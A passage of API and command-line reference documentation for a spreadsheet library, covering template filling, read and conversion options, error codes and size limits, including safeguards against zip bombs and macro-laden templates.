| `maxSourceBytes` | 64 MiB | The largest source. A larger source fails with `LIMIT`. |
| `maxUncompressedBytes` | 256 MiB | The most bytes that one pass over the template can inflate. Each fill has its own budget. |
| `sheet` | all sheets | Only this sheet can hold an area. A `{{key}}` cell on another sheet is a single value. |
| `area` | the `{{key}}` row | `{ table: 'Sales' }` or `{ sheet: 'Data', cell: 'A5' }`. With this option, the one area has this place, and every other `{{key}}` cell is a single value. |
| `allowActiveContent` | `false` | Copy external links, OLE objects, form controls, data connections, macro sheets, web extensions and external relationships (other than hyperlinks) as they are. Without it, a template with such a part fails with `ACTIVE_CONTENT`. |
| `password` | none | The password of an encrypted `.xlsx` template. The files that you fill do not get it. To protect them, give `password` to `createWriter`. See [Write a file with a password](#write-a-file-with-a-password). |

`openTemplate` reads and checks everything that it can before an output exists. A bad template fails here, and no output file exists. When the areas depend on the option `values` of `createWriter`, the library cannot check the rows of the areas yet. It checks them at the first write, and the error comes from `writeRows`, `writeObjects`, `writeChunk` or `end`. `maxSourceBytes` and `maxUncompressedBytes` must be finite numbers of 0 or more. Another value is a `TypeError`.

**`XlsxTemplate`**

| Member | What it does |
|---|---|
| `areas` | The areas that the markers decide, as `{ name, sheet, row, firstColumn, lastColumn, keys }`. It is empty when the areas depend on `values`. |
| `area` | The first item of `areas`, or `undefined`. |
| `markers` | A copy of the list of the `{{key}}` cells, as `{ key, area, sheet, cell }`. |
| `createWriter(output, options?)` | Makes a `TemplateWriter`. It is sync. `output` is a path or a `Writable`. It throws `BAD_AREA`, `NO_AREA` or `MISSING_VALUE` before an output exists. It throws `CLOSED` after `template.close()`, a `TypeError` for a `maxRows` that is not a whole number of 1 or more, and `LIMIT` for more than 64 areas. The library opens the output file at the first write, when the plan of the areas is ready. An error that comes while the library builds the plan (`UNSUPPORTED_FEATURE`, `LIMIT`, `NO_AREA` or `BAD_AREA` from the analysis of the template) leaves an existing file untouched. Each later error (`UNKNOWN_KEYS`, `NO_KEYS`, `AREA_ORDER`, the row limit or any write error) also keeps an existing file. See [The output file](#the-output-file). |
| `close()` | Removes the temporary copy of a `Readable` source. A writer that is still open fails with `CLOSED`, and an existing output file does not change. After `close()`, `createWriter` throws `CLOSED`. |

The options of `createWriter` are `values` (the single values, by key), `maxRows` (the most rows in a sheet, 1,048,576 by default. A higher number becomes 1,048,576), `backgroundCompression` (as in `createXlsxWriter`), `logger`, `detectNumbers`, `dateTimeZone` (`'local'` by default), `maxHtmlCells`, `password` and `richText`. `password` is the password of the new file: see [Write a file with a password](#write-a-file-with-a-password). For `richText`, see [Rich text](#rich-text).

`maxHtmlCells` (default 500,000,000) is the limit for the cells that the writer makes from HTML input (`writeChunk`), over all areas and sheets. It counts the cells of `colspan`, `rowspan` and padding. It does not count `writeRows` and `writeObjects`. Past the limit, the writer throws `WorkbookLimitError` with the code `LIMIT`, and an existing output file does not change. `Infinity` sets no limit.

**`TemplateWriter`**

| Member | What it does |
|---|---|
| `writeRows(rows)` | Writes `RowInput[]` into the only area. The cell at index `i` goes to column `firstColumn + i`. A `null`, `undefined` or `''` (empty string) value keeps the cell of the template (its formula or constant). `colspan`, `rowspan` and `skipRows` work. A row with `header: true` throws. |
| `writeObjects(objects)` | Writes objects into the only area. A key goes to the columns of its marker or table column. A table area also accepts a key that differs only in upper and lower case, when exactly one column has that name. An exact name has priority. The library ignores a key that no column has. But an object with keys and no key of the area fails with `UNKNOWN_KEYS`. |
| `writeChunk(html)` | Writes `<tr>` and `<td>` rows into the only area, by position. |
| `area(name)` | Gives an object with `writeRows`, `writeObjects` and `writeChunk` for one area. It throws `NO_AREA` for an unknown name. |
| `areaNames` | The names of the areas, in the order of the sheets. |
| `end()` | Completes the file. Gives `{ rows, sheet, firstRow, lastRow, movedRows, areas }`. The first four fields describe the first area. `areas` has `{ name, sheet, rows, firstRow, lastRow }` for each area. `movedRows` is the number of rows that moved down. |
| `abort(error?)` | Stops the fill. An existing output file does not change. When `end()` already replaces the file, `abort` waits for the result and does not change it. |
| `rowCount`, `remainingRows` | The rows of the sheet up to the last row that you wrote, and the rows that the sheet can still hold. Before the first write, they use the template when the library already knows the areas (`openTemplate` finds them when the markers decide). Else `remainingRows` is `maxRows`, and it is exact after the first write. |

The output cannot be the template file. `createWriter` then throws `XlsxReadError` with the code `IO` and does not change the template.

If a call fails, the writer aborts, and an existing output file does not change. After `end()` or `abort()`, the write methods and `end()` fail with `CLOSED`. `abort()` after `end()` does nothing, and `area(name)` still gives an area writer, but its write methods fail with `CLOSED`.

**`TemplateError`** is a class with a `code`. See [Errors](#errors).

### Read options

| Option | Default | Meaning |
|---|---|---|
| `sheet` | the first worksheet | The sheet name or the sheet index from 0. Without this option, the reader skips chart sheets and macro sheets before the first worksheet. An unknown sheet causes an error that lists the names. |
| `dates` | `true` | A number with a date format becomes a `Date`. With `false`, you get the serial number. |
| `dateTimeZone` | `'local'` | `'local'` or `'utc'`. The same meaning as in the writer, so write and read give the same `Date`. |
| `blankRows` | `false` | With `true`, rows that are not in the file come as empty rows, so `row.number` has no gaps. |
| `types` | `true` | HTML tables and tab-separated text have no cell types. With `true`, the reader gives numbers, `TRUE` and `FALSE`, and ISO dates, and it uses the Excel hints. With `false`, each cell is text. Other formats ignore it. See [the typing rules](#typing-of-html-and-tab-separated-cells). |
| `password` | none | The password of an encrypted `.xlsx` or `.xls` file, 1 to 255 UTF-16 units. See [Read a file with a password](#read-a-file-with-a-password). |
| `maxSharedStringBytes` | 268,435,456 | The limit for the shared string table. Give it to `readRows`, `readObjects` or `workbook.rows()`. `openWorkbook` does not use it. See [Limits](#limits). |
| `maxSourceBytes` | no limit | The limit for the size of the source in bytes. A `Readable` goes to a temporary file, and the copy stops at the limit with an `XlsxReadError` with the code `LIMIT`. The reader removes the temporary file. A file path and a `Buffer` above the limit also cause `LIMIT`. Set it on a server that reads files from users. |
| `maxTextChars` | 1,073,741,824 | The limit for the total text that the workbook gives out, in UTF-16 code units (the `length` of the strings). The reader adds the length of each text cell, from a shared string or from inline text, each time a row gives it out. It counts across all `rows()` calls of one open workbook. A shared string that many cells use counts for each cell. Past the limit, the reader throws `XlsxReadError` with the code `LIMIT` and a message that names `maxTextChars`. It stops a small file that repeats one long string in many cells. `Infinity` sets no limit. Set a lower value on a server that reads files from users. |
| `maxCells` | 500,000,000 | The limit for the cell slots that the workbook gives out. A row has one slot for each column up to its last cell, with the empty cells before it. A cell in column XFD is 16,384 slots. A row without a cell counts as one slot, so blank rows count too. The reader adds the slots of each row each time a row gives it out. It counts across all `rows()` calls of one open workbook, for all formats. Past the limit, the reader throws `XlsxReadError` with the code `LIMIT` and a message that names `maxCells`. It stops a small file that makes many slots. One example is an HTML table with a `rowspan` of 65,534 on 16,384 columns, and then many short rows. `Infinity` sets no limit. Set a lower value on a server that reads files from users. |
| `maxUncompressedBytes` | no limit | The limit for the bytes that the reader inflates from all zip entries together. The reader counts the real bytes, not the sizes in the zip headers. It also refuses at once an entry with a header size above the remaining limit. Set it for files from users, as a guard against zip bombs. For an `.ods` file, the open counts the bytes of all sheets, and each `rows()` call counts the bytes of its sheet. For an `.xls` file, it limits the bytes that the reader takes from the file streams. It counts all passes and all sheets of one open workbook. For an HTML, SpreadsheetML or tab-separated file, it limits the bytes that the reader reads from the file. It counts all passes: the pre-pass, the conversion of UTF-16 or multi-byte text and each `rows()` call. The conversion counts the source bytes once. The pre-pass and each `rows()` call then count the UTF-8 bytes that they read from the temporary file. This is up to 3 times the source size for each pass. A tab-separated file has no temporary file, so each pass counts the source bytes. `openWorkbook(source, { maxUncompressedBytes })` also takes it. |
| `encoding` | none | The text encoding of HTML, SpreadsheetML and tab-separated files. It takes the labels of the [Text encodings](#text-encodings) table, in any case. The order is: byte order mark, then `encoding`, then the `<meta charset>` or the XML declaration, then the sniff. The option has no effect on `.xlsx`, `.xls` and `.ods` files. A label that the reader does not know is a `TypeError`. `xlsxToCsv` and `xlsxToJson` take it too. |
| `formulas` | `false` | With `true`, a formula cell is a `FormulaValue` with the formula text and the saved result. See [Read formulas](#read-formulas). |
| `headerRow` | the first row with a value | `readObjects` only. The row number of the header. |

### Values

| In the file | You get |
|---|---|
| Text (shared, inline or formula text) | `string` |
| Number | `number` |
| Number with a date or time format | `Date` (or the number, with `dates: false`) |
| Number with a duration format such as `[h]:mm` | `number`: the number of days. 36 hours is `1.5`, so hours are the value times 24. |
| `TRUE` or `FALSE` | `boolean` |
| Error such as `#DIV/0!` | the error text as a `string` |
| Formula | the result that the file saved. With `formulas: true`, a [`FormulaValue`](#read-formulas) with the formula text and the result. |
| Empty cell | `null` |

An `.xls` file gives the same values as the same workbook saved as `.xlsx`. A row has no empty cells at its end. A duration format has `[h]`, `[m]` or `[s]`, and no year or day. A time of day, such as `h:mm`, gives a `Date` on 1899-12-30. The 1904 date system works. The reader decodes `_x000D_` escapes and the 5 XML names and numeric references. It does not accept a DTD or custom entities.

### Conversion options

#### xlsxToCsv options

Options: all `readRows` options (`sheet`, `dates`, `dateTimeZone`, `blankRows`, `encoding`, `maxSharedStringBytes`, `maxUncompressedBytes`, `maxSourceBytes`, `maxTextChars`, `maxCells`, `password`) and these:

| Option | Default | Meaning |
|---|---|---|
| `maxOutputBytes` | 4,294,967,296 | The most bytes that the function writes. It never writes more. Past the limit, it throws `XlsxReadError` with the code `LIMIT`. `Infinity` sets no limit. |
| `delimiter` | `,` | One character. It cannot be `"`, CR or LF. |
| `eol` | `'\r\n'` | `'\r\n'` (RFC 4180) or `'\n'`. |
| `bom` | `false` | `true` writes the UTF-8 byte order mark, so that Excel opens the file as UTF-8. |
| `escapeFormulas` | `false` | `true` puts a `'` before a text that starts with `=`, `+`, `-`, `@`, a tab or a CR. |

#### xlsxToJson options

Options: all `readRows` options, and:

| Option | Default | Meaning |
|---|---|---|
| `maxOutputBytes` | 4,294,967,296 | The same as for CSV. |
| `format` | `'json'` | `'json'` is one array of objects, written as `[\n{...},\n{...}\n]`. `'ndjson'` is one object on each line. |
| `rows` | `'objects'` | `'objects'` uses the header row for the keys. `'arrays'` writes the values of each row as an array. |
| `headerRow` | the first row with a value | The row number of the header row. |

#### csvToXlsx options

Options: all writer options (`sheetName`, `columnWidths`, `freezeRows`, `maxRows`, and so on, but not `detectNumbers` and `maxHtmlCells`) and these:

| Option | Default | Meaning |
|---|---|---|
| `delimiter` | `'auto'` | One character, or `'auto'`. `'auto'` counts `,`, `;`, tab and `\|` outside quotes in the first line (64 KiB at most) and takes the most frequent. With no match, it uses a comma. |
| `encoding` | `'utf8'` | The labels of the [Text encodings](#text-encodings) table, in any case, for example `'shift_jis'`, `'gb2312'`, `'euc-kr'`, `'windows-1251'`, `'iso-8859-2'`, `'koi8-r'`, `'latin1'` (windows-1252) and `'utf16le'`. A UTF-8, UTF-16LE or UTF-16BE byte order mark wins over this option, and the parser removes it. A label that the function does not know is a `ConvertError` with the code `BAD_OPTION`. |
| `header` | `true` | The first record is the header row. It is bold and frozen (`freezeRows: 1`, unless you set `freezeRows`). |
| `types` | `true` | Numbers, dates and `TRUE` and `FALSE` get types. With `false`, all cells are text. |
| `sheetOverflow` | `'error'` | `'error'` throws `SheetRowLimitError` when a sheet is full. `'newSheet'` continues on `Sheet1 (2)`, `Sheet1 (3)` and so on, and repeats the header row. |
| `skipEmptyLines` | `true` | Lines without any character are not rows. `""` is not an empty line. |
| `maxCells` | 500,000,000 | The most cells that the function writes, with the header rows and the cells that fill a short record, over all sheets. Past the limit, it throws `WorkbookLimitError` with the code `LIMIT`. `Infinity` sets no limit. |

#### jsonToXlsx options

Options: all writer options (but not `detectNumbers` and `maxHtmlCells`) and these:

| Option | Default | Meaning |
|---|---|---|
| `format` | `'auto'` | `'array'` (`[{...},{...}]`), `'ndjson'`, or `'auto'`: a first byte `[` means an array. |
| `objectColumns` | the keys of the first object | `writeObjects` columns: `key`, `header`, `type`, `format`, `style`, `list`. |
| `types` | `false` | JSON has its own types, so a string stays text. With `true`, a number in a string becomes a number (`007` stays text), and a column whose first value looks like a date gets the date type. A time that ends in `Z` or has an offset gives the UTC date and time. |
| `maxRecordBytes` | 16,777,216 | The most bytes of one object. |
| `extraKeys` | `'error'` | `'error'` or `'ignore'`. What to do with a key that the first object does not have. It has an effect only when you do not set `objectColumns`. |
| `sheetOverflow` | `'error'` | The same as for CSV. |
| `maxCells` | 500,000,000 | The same as for CSV. An empty cell of a missing key counts. |

#### xlsToXlsx options

It takes the read options `sheet`, `dates`, `dateTimeZone`, `types`, `encoding`, `maxSharedStringBytes`, `maxUncompressedBytes`, `maxSourceBytes`, `maxTextChars` and `maxCells`. The option `sourcePassword` is the password of the source, 1 to 255 UTF-16 units. The option `outputPassword` sets the password of the new file. An option `password` causes a `TypeError`. It takes the options `header`, `sheetOverflow`, `sheetName`, `freezeRows` and the layout options of `csvToXlsx`.

### Command line options

| Option | Meaning |
|---|---|
| `--from <format>`, `--to <format>` | `xlsx`, `xls`, `ods`, `html`, `xml`, `spreadsheetml`, `csv`, `tsv`, `json` or `ndjson`. They replace the extension. `xls`, `ods`, `html`, `xml` and `spreadsheetml` all mean a workbook file, and they are for input only. `--to html` and `--to xml` cause a usage error. |
| `--password-file <file>` | The first line of the file is the password of an `.xlsx` or `.xls` input. The variable `XLSX_TOOLS_PASSWORD` does the same. A conversion from CSV or JSON does not take this option. |
| `--output-password-file <file>` | The first line of the file is the password to open the `.xlsx` output. The variable `XLSX_TOOLS_OUTPUT_PASSWORD` does the same. A CSV or JSON output does not take them. |
| `--sheet <name or index>` | The sheet to read. A value of only digits is the name of a sheet that has this name, and an index when there is none. For `.xlsx` output from CSV or JSON, it is the name of the sheet. For `.xls` to `.xlsx`, it is the sheet to read, and the new sheet has the same name. |
| `--delimiter <character>` | Also `tab`, `comma`, `semicolon`, `pipe`, and `auto` for CSV input. |
| `--bom`, `--eol <lf\|crlf>`, `--escape-formulas` | CSV output. |
| `--format <json\|ndjson>`, `--arrays`, `--header-row <number>` | JSON output. |
| `--no-header`, `--no-types` | CSV input. `--no-header` also turns off the header style for a workbook file to `.xlsx`. `--no-types` also gives text cells for HTML and tab-separated input. |
| `--encoding <label>` | The text encoding of the input. It takes the labels of the [Text encodings](#text-encodings) table. It applies to CSV input and to HTML, SpreadsheetML and tab-separated input. A byte order mark wins. A label that the tool does not know is a usage error with the exit code 2. |
| `--no-auto-width` | `.xlsx` output: calculate no column width and hold back no rows. |
| `--max-column-width <n>` | `.xlsx` output: the largest calculated width, from 1 to 255. The default is 50. |
| `--types` | JSON input: type the text. |
| `--extra-keys <error\|ignore>` | JSON input. What to do with a key that the first object does not have. The default is `error`: the command stops with `UNKNOWN_KEY`. `ignore` does not write the key. |
| `--utc`, `--serial-dates` | Dates in UTC. The serial number of a date cell. |
| `--sheet-overflow <error\|new-sheet>` | `.xlsx` output with a full sheet. |
| `--max-uncompressed-bytes <number>` | The limit for the bytes that the reader inflates from an `.xlsx` or `.ods` file, or takes from an `.xls`, HTML, SpreadsheetML or tab-separated file. Use it for files from users. |
| `--max-source-bytes <number>` | The limit for the size of the input, also for standard input. Use it for files from users. |
| `--max-text-chars <number>` | The limit for the total text that the reader gives out, in UTF-16 characters. The default is 1073741824. |
| `--max-cells <number>` | For a workbook input, the limit for the cell slots that the reader gives out. A row has one slot for each column up to its last cell. For CSV and JSON input, the limit for the cells that the tool writes. The default is 500000000. |
| `--max-output-bytes <number>` | CSV and JSON output: the most bytes that the tool writes. The default is 4294967296. |

Each `--max-...` limit also takes `none`, for no limit. `--max-column-width` is not a limit of this kind.

Exit codes: 0 done, 1 conversion error, 2 usage error. The command prints the message and the code to standard error, for example `xlsx-tools: error: ... [BAD_CSV]`. It prints no stack trace. When the reader of standard output closes early (`| head`), the command stops and exits with 0.

### Errors

Every error has a `code`. Match on `error.code`, not on the message. The command line prints the code in brackets. See [Command line options](#command-line-options).

A read can give some rows before an error. The number of these rows can be different for each file, and it can change in a later version. After an error, do not use the rows that you already have.

| Class | Code | Cause | What to do |
|---|---|---|---|
| **Read** (`XlsxReadError`) | | | |
| | `NOT_ZIP` | The file is not a workbook. The message names the formats that the reader opens. | Check the file. |
| | `BAD_ZIP` | The CRC-32 of a part that the reader reads to the end does not match. If your loop stops early, or if the read stops with `LIMIT`, the reader does not check the rest of the part. | Get the file again. |
| | `BAD_ZIP` | An encrypted `.xlsx` file is damaged, or a program changed it after the encryption. | Get the file again. |
| | `BAD_ZIP` | `openTemplate` finds a zip entry name that is not valid UTF-8. The normal reader does not refuse it. | Save the file again in Excel. |
| | `BAD_XLS` | A damaged compound file or a damaged BIFF record. A chain loop, a sector outside the file, and a size that the file cannot hold cause `BAD_XLS` or `LIMIT`. A record that is too long or cut short causes `BAD_XLS`. A damaged `.xls` file never causes a hang or a crash. | Get the file again. |
| | `ENCRYPTED` | An `.xls` or `.xlsx` file with a password, and no option `password`. | Give the password with the option `password`. In `xlsToXlsx`, use `sourcePassword`. |
| | `ENCRYPTED` | An `.ods` file with a password, or an encrypted zip entry. The reader cannot open it, with or without a password. | Remove the password in Excel or LibreOffice. |
| | `WRONG_PASSWORD` | The password is wrong. | Give the right password. |
| | `MISSING_PART` | A part that the format needs is not in the file. | Check the file. |
| | `BAD_XML` | A bad XML or HTML file. A sheet whose start and end tags do not agree at the end of its rows. A DOCTYPE, an entity declaration, a lone surrogate reference, or a NUL character in SpreadsheetML. Also a file that ends inside a comment, a declaration, a raw text element (`<script>`, `<style>`, `<textarea>`, `<title>`, `<xmp>`, `<iframe>`, `<noembed>`, `<noframes>` or `<noscript>`), a `<plaintext>` element or a quoted attribute value. The HTML input of the writer fails in the same cases. | Check the file. |
| | `BAD_VALUE` | A value that the format does not allow. Examples: a shared formula without a master before it, a bad `ref`, a bad array range. | Check the file. |
| | `LIMIT` | A reader limit, or `maxOutputBytes` of `xlsxToCsv` and `xlsxToJson`. The message names the option and the value. See [Limits](#limits). | Set the limit higher, or reject the file. |
| | `UNSUPPORTED` | The file is a flat `.fods` file, an OpenOffice.org 1.x file or an OpenDocument file that is not a spreadsheet. The file is an XML file that is not SpreadsheetML. The file is only the workbook part (`xl/workbook.xml`) of an `.xlsx` file. The file is an HTML page with no table. The file is the main page of an Excel web page with frames. The file has UTF-32 text, or an encoding that the reader does not read. The message lists the encodings that the reader reads. The file has comma-separated text. The file is Excel 5.0 or 95 (BIFF5), or Excel 2.x to 4.x. `rows()` of a chart sheet or a macro sheet. A cell for a row that the reader already gave from an `.xls` file. An encryption that the reader does not read, for example XOR obfuscation. An encrypted `.xlsx` file that holds an `.ods` file. | Open the file in Excel and save it as `.xlsx`. For CSV, use `csvToXlsx`. |
| | `UNKNOWN_SHEET` | The sheet name or index does not exist. The message lists the names. | Use a name from `sheets`. |
| | `CLOSED` | You used the workbook after `close()`. | Open the workbook again. |
| `TypeError` | | The reader option `encoding` is not a label that the reader knows (`encoding must be a supported text encoding label`). The reader throws it before it opens the file. | Use a label of the [Text encodings](#text-encodings) table. |
| | `IO` | The reader cannot read the file, or cannot copy the stream to a temporary file. | Check the path and the disk. |
| **Convert** (`ConvertError`) | | `error.record` is the number of the CSV record or JSON object. Reading an `.xlsx` file can also throw `XlsxReadError`. | |
| | `BAD_OPTION` | A bad option value. A CSV `encoding` that the function does not know is one case. The message lists the names. Also an output that is the input file. | Fix the option, or use another output file. |
| | `BAD_CSV` | The CSV text is not valid. | Check the file. |
| | `BAD_JSON` | The JSON text is not valid. | Check the file. |
| | `BAD_VALUE` | A value that the conversion cannot use. | Check the file. |
| | `FIELD_TOO_LONG` | A CSV field is past the limit. Also an unclosed quote. | Check the file. |
| | `TOO_MANY_FIELDS` | A CSV record has more fields than the limit. | Check the file. |
| | `RECORD_TOO_LARGE` | A CSV record or a JSON object is past the limit. | Check the file, or set `maxRecordBytes` for JSON. |
| | `TOO_DEEP` | A JSON object has too many levels. | Check the file. |
| | `UNKNOWN_KEY` | A JSON object has a key that the first object does not have. | Set `objectColumns`, or set `extraKeys: 'ignore'`. |
| **Pictures** (`ImageError`) | | | |
| | `BAD_IMAGE`, `UNSUPPORTED_IMAGE`, `IMAGE_TOO_LARGE`, `IMAGE_SOURCE` | A bad image. The writer skips it. With `onImageError: 'error'`, the export stops. | Fix the image, or use `onImageError: 'skip'`. |
| | `TOO_MANY_IMAGES`, `TOO_MANY_IMAGE_FILES`, `IMAGE_TOTAL_TOO_LARGE`, `TOO_MANY_ENTRIES` | A workbook limit. The export always stops, also with `onImageError: 'skip'`. An invalid option or size causes a normal `Error`. | Use fewer or smaller pictures. See [Limits](#limits). |
| **Charts** (`ChartError`) | | A chart error stops the export. An old file at the path does not change, and each later call fails. You cannot skip a bad chart and continue. | |
| | `BAD_RANGE` | A range is not a column or a range of one row or one column, or it is outside the sheet. Also a `{ key }` that the data sheet does not have or that the writer did not store (key limit). Also a key in more than one column, or a key that shares its column with a different key. | Use a column letter or a range. |
| | `BAD_SHEET` | `dataSheet` does not exist. | Write the data sheet first. |
| | `BAD_OPTION` | A wrong value, for example an unknown `type`, a text that is too long, or a color that is not `#RRGGBB`. | Fix the option. |
| | `TOO_MANY_SERIES` | Too many series, or a pie chart without exactly one series. | Use fewer series. |
| | `TOO_MANY_CHARTS` | Too many charts on a sheet or in a workbook. | Use fewer charts. |
| **Template** (`TemplateError`) | | A rule of the template. A problem with the file itself is an `XlsxReadError` (`NOT_ZIP`, `BAD_ZIP`, `MISSING_PART`, `BAD_XML`, `LIMIT`, `UNSUPPORTED`, `CLOSED`). | |
| | `NO_AREA` | The template has no `{{key}}` cell that is not a single value. Or the table or the sheet that you named does not exist. Also an unknown area name in `writer.area(name)`. | Type `{{key}}` in each column of one row, or name the area with the option `area`. The message lists the tables or the areas. |
| | `BAD_AREA` | Markers that are not in `values` are in more than one row. Markers of one area are in more than one row. Two areas share a row. A single value is in the row of an area. A merge crosses the area row. You called `writeRows`, `writeObjects` or `writeChunk` on a template with more than one area. | Give the single values in `values`. Write the area keys as `{{area.key}}`. Put each area in its own rows. Use `writer.area(name)`. |
| | `NO_KEYS` | `writeObjects` on an area that has no keys (a cell area, or a row of text). | Put `{{key}}` in the cells of the area row, name a table, or use `writeRows`. |
| | `UNKNOWN_KEYS` | An object for `writeObjects` has keys, and none of them is a key of the area. The message lists up to 10 keys of the object and up to 20 keys of the area. | Use the key names of the area. A table area also accepts a name that differs only in upper and lower case. |
| | `UNSUPPORTED_FEATURE` | A feature that the library cannot move when it adds rows. Also a 3-D reference over an area sheet. Also a relative reference to a row below the area in the area row. Also a header row or a picture in the rows that you write, and a picture in `values`. See [Fill a template](#fill-a-template). | Do what the message says. Remove the feature, use one reference for each sheet, or use an absolute reference. |
| | `MACROS` | The template is `.xlsm` or `.xltm`, or it has a `vbaProject.bin` part. | Save the template as `.xlsx` or `.xltx` without macros. |
| | `ACTIVE_CONTENT` | The template has external links, OLE objects, form controls, data connections, macro sheets, web extensions or a relationship to another file. | Remove them. Or pass `allowActiveContent: true` when you trust the template. |
| | `MISSING_VALUE` | A `{{key}}` cell outside the area has no value in `values`. `createWriter` throws it before it makes the output. | Pass the key in `values`, or remove the cell. |
| | `AREA_ORDER` | You wrote to an earlier area after a later area. | Fill the areas in the order of the sheets. |
| | `TOO_MANY_CELLS` | A row for `writeRows` or `writeChunk` has more cells than the area has columns. The message gives both numbers. | Remove the extra cells, or add columns to the area row. |
| | `CLOSED` (`XlsxReadError`) | You called `createWriter` after `template.close()`, or a write method or `end()` after `end()`, `abort()` or `close()`. | Open the template again, or make a new writer. |
| **Writer** | | | |
| | `SheetRowLimitError` | More rows than the sheet holds. | Start a new sheet with `addSheet` before the limit. For the conversions, set `sheetOverflow: 'newSheet'`. |
| | `WorkbookLimitError` | `addSheet` would make a file with more zip entries than the reader opens. | Use fewer sheets, pictures or charts. |
| | `WorkbookLimitError` (code `LIMIT`) | More than 65,490 different cell styles in a file. | Use fewer different colors, fonts, borders, alignments or number formats. |
| | `WorkbookLimitError` (code `LIMIT`) | More cells than `maxCells`, in `csvToXlsx` or `jsonToXlsx`, or more cells than `maxHtmlCells` from HTML input. | Set the limit higher, or reject the input. |
| | `TypeError` | `maxTextChars`, `maxCells`, `maxHtmlCells` or `maxOutputBytes` is not a number of 0 or more. | Give a number, or `Infinity`. |
| | `TypeError` | The option `password`, `sourcePassword` or `outputPassword` is not a string of 1 to 255 UTF-16 units. | Give a valid password. |
| | `TypeError` | The password of an output is `VelvetSweatshop`. | Use a different password. |
| | `TypeError` | `addSheet` got the option `password`. | Give the password to `createXlsxWriter`. To protect the sheet from changes, use `protection.password`. |
| | `TypeError` | `protection.password` is not a string of 1 to 255 UTF-16 units. | Give a valid password, or leave it out. |
| | `Error` | A bad `protection`: not `true`, `false` or an object, an unknown key, an unknown name in `allow`, or a value that is not `true` or `false`. The same applies to `locked` of a column. | Change the option. |
| | `Error` | A bad rule of `conditionalFormats`: an unknown key, type or operator, a bad range, value, style or color, or a limit of a rule. The message has the number of the rule. | Change the rule. |
| | `Error` | More than 1,000 conditional formats on a sheet, or more than 1,048,576 characters in their formulas and texts. | Use fewer or shorter rules. |
| | `WorkbookLimitError` (code `LIMIT`) | More than 10,000 conditional formats in a workbook. | Use fewer rules or sheets with rules. |
| | `WorkbookLimitError` (code `LIMIT`) | An export with a password is larger than 2,097,152,000 bytes. | Write more than one file. |
| | `WorkbookLimitError` (code `LIMIT`) | More than 65,536 comments or 67,108,864 characters of comment text in a workbook, or more than 1,024 different comment authors on a sheet. | Use fewer or shorter comments, or fewer authors. |
| | `Error` | A bad value of `comment()`: an image or a comment, an unknown setting, or a bad type or size. | Change the value or the note. |
| | `TypeError` | An option has a name that the function does not have. The message lists the right names. In `addChart`, it is a `ChartError` with the code `BAD_OPTION`. | Fix the name. Give each function only its own options. |
| | `TypeError` | `xlsToXlsx` got the option `password`. | Use `sourcePassword` or `outputPassword`. |
| | `Error` | A value past an Excel limit, or a bad `autoWidth`, `maxColumnWidth`, sheet `state` or `verticalAlign`. A workbook with no visible sheet. Examples: a style, a number format, a column, a merged cell, a formula, a link, a list, a sheet name and an array range. | See [Limits](#limits). |

The command line has the exit codes 0 (done), 1 (conversion error) and 2 (usage error).

## Limits

| What | Limit | Set with | Past the limit |
|---|---|---|---|
| **Writer** | | | |
| Rows in each sheet, with the header | 1,048,576 | `maxRows` (lower only) | `SheetRowLimitError` |
| Columns in a row | 16,384 | fixed | A `colspan` stops at the last column. A cell after it causes an `Error`. |
| Fields in a row of `createCsvWriter` | 16,384 | fixed | `ConvertError` `TOO_MANY_FIELDS` |
| Text in a cell | 32,767 characters | fixed | The writer keeps the first 32,767 characters, also while it reads the HTML. It removes half of a surrogate pair at the cut. |
| Runs in a rich text cell | 1,024 | fixed | `richText` throws an `Error`. In HTML, the rest of the text has the format of the cell. |
| Open format tags in an HTML rich text cell | 256 | fixed | The writer ignores the next tags. |
| Font size of a run | 1 to 409 points | fixed | `richText` throws an `Error`. In HTML, the writer ignores the size. |
| Comments in a workbook | 65,536 | fixed | `WorkbookLimitError` `LIMIT` |
| Text of all comments in a workbook | 67,108,864 characters | fixed | `WorkbookLimitError` `LIMIT` |
| Text of a comment | 32,767 characters | fixed | The writer keeps the first 32,767 characters. |
| Name of a comment author | 255 characters | fixed | The writer keeps the first 255 characters. |
| Different comment authors on a sheet | 1,024 | fixed | `WorkbookLimitError` `LIMIT` |
| Width and height of a comment box | 20 to 1,000 pixels | `width`, `height` | `Error`. From HTML, the default size. |
| Different cell styles in a file, with the unlocked styles of protected sheets | 65,490 | fixed | `WorkbookLimitError` `LIMIT` |
| Password of a sheet (`protection.password`) | 1 to 255 UTF-16 units | fixed | `TypeError` |
| Conditional formats on a sheet | 1,000 | fixed | `Error` |
| Conditional formats in a workbook. The sheets of `sheetOverflow` count one time. | 10,000 | fixed | `WorkbookLimitError` |
| Ranges in a conditional format | 64 | fixed | `Error` |
| Formula in a conditional format | 8,192 characters (also the limit of Excel) | fixed | `Error` |
| Text value in a conditional format | 255 characters (also the limit of Excel) | fixed | `Error` |
| Formulas and texts of the conditional formats of a sheet | 1,048,576 characters | fixed | `Error` |
| Number format | 255 characters | fixed | `Error` |
| Merged cells in a sheet | 1,048,576 | fixed | `Error` |
| Formula | 8,192 characters | fixed | `Error` |
| Link (the limit of `HYPERLINK` in Excel) | 255 characters | fixed | `Error` |
| Dropdown list items | 255 characters with the commas, no comma in an item | fixed | `Error` |
| `listFormula` | 8,192 characters | fixed | `Error` |
| Array formula range | 1,048,576 cells | fixed | `Error` |
| Column width | more than 0, at most 255 | `columns`, `columnWidths` | `Error` |
| Calculated column width | 10 to 50 characters | `maxColumnWidth` (1 to 255) | `Error` for a bad value |
| Number format length for the width estimate | 255 characters | fixed | A longer format counts as General. |
| Row height | 15 to 409.5 points | `maxRowHeight` | |
| Width sample | 1,000 rows, 131,072 cells, 1,048,576 characters | `widthSampleRows`, `columnWidths` | The widths come from the rows that the writer holds. |
| Sheet name | 1 to 31 characters, no `[ ] : * ? / \`, unique without regard to case | | `Error` |
| Conversion row batch to the writer | 256 rows, 65,536 cells, 1,048,576 characters | fixed | |
| Zip entries in the output | 20,000 | fixed | `ImageError` `TOO_MANY_ENTRIES`, `WorkbookLimitError` |
| Cells that `csvToXlsx` and `jsonToXlsx` make | 500,000,000 | `maxCells` | `WorkbookLimitError` `LIMIT` |
| Cells that HTML input makes, also in a template writer | 500,000,000 | `maxHtmlCells` | `WorkbookLimitError` `LIMIT` |
| **Conversions to CSV and JSON** | | | |
| Bytes written | 4,294,967,296 | `maxOutputBytes` | `LIMIT` |
| **Pictures** | | | |
| One picture | 16 MiB | `maxImageBytes` | Skip, or `IMAGE_TOO_LARGE` |
| Pictures in a workbook (with skipped pictures) | 100,000 | `maxImages` | `TOO_MANY_IMAGES` |
